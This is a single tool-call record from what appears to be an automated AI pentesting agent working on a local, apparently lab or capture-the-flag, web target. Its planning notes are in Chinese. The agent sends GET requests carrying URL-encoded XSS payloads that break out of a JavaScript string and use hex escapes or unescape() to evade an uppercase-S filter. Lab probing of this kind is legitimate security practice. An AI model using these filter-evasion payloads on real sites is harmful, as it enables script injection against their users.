# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试单引号与免引号unescape变体规避大写S过滤

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 确认单引号存活与 unescape 正则 source payload 回显存活；被拦截则换 concat 变体","directly_call_identifier":"probe_quote_and_escape_free_payloads","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32881","concurrent":1,"delay-seconds":0,"https":"no","max-body-size":8192,"method":"GET","paths":"|-\n    /page?name=%5C%22%3Balert(%27%5Cx58%5Cx53%5Cx53%27)%3B%2F%2F\n    /page?name=%5C%22%3Balert(unescape(/%58%53%53/.source))%3B%2F%2F\n","redirect-times":3,"timeout":10},"human_readable_thought":"测试单引号与免引号unescape变体规避大写S过滤","next_movements":[{"content":"无尖括号JS闭合payload：\\\\\" 中和转义已确认存活，测试含XSS输出的免引号/单引号变体","id":"task_1_3_2","op":"doing"}]}
```

